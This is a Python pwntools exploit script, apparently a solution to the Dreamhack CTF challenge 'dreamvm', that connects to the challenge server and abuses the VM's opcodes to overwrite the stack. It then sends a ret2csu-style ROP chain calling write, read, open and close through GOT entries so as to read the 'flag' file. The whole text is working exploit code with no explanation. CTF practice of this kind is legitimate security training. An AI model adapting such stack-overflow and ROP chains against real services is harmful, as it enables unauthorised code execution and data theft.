from pwn import *

#p = process("./dreamvm")
p = remote("host3.dreamhack.games", 8365)
e = ELF("./dreamvm")

writeGot = e.got["write"]
readGot = e.got["read"]
closeGot = e.got["close"]
openGot = e.got["open"]

caller = 0x4008e0
setter = 0x4008fa

def push():
    p.send(b"\x01")
def pop():
    p.send(b'\x02')
def addValue(value):
    p.send(b'\x03')
    p.send(value)
def addStackPointer(pointer):
    p.send(b'\x04')
    p.send(pointer)
def write():
    p.send(b'\x05')
def read():
    p.send(b'\x06')
def eof():
    p.shutdown("send")


sended =0
addStackPointer(p64(8*32+48))
sended += 9

for i in range(8*4):
    read()
    push()
    sended += 2

p.send(b'\x00')
sended += 1

p.send(b'\x00' * (0x80-sended))
sended = 0x80
p.send(b'flag\x00')
sended += len(b'flag\x00')
p.send(b'\x00' * (0x100 - sended))

p.send(p64(caller))
p.send(p64(0x100))
p.send(p64(0x601020))
p.send(p64(0))
p.send(p64(writeGot))
p.send(p64(1))
p.send(p64(0))
p.send(p64(setter))

p.send(p64(caller))
p.send(p64(0x100))
p.send(p64(0x601020))
p.send(p64(3))
p.send(p64(readGot))
p.send(p64(1))
p.send(p64(0))
p.send(p64(setter))

p.send(p64(caller))
p.send(p64(0))
p.send(p64(0))
p.send(p64(0x601040 + 0x80))
p.send(p64(openGot))
p.send(p64(1))
p.send(p64(0))
p.send(p64(setter))

p.send(p64(caller))
p.send(p64(0x100))
p.send(p64(0x601020))
p.send(p64(3))
p.send(p64(closeGot))
p.send(p64(1))
p.send(p64(0))
p.send(p64(setter))

p.interactive()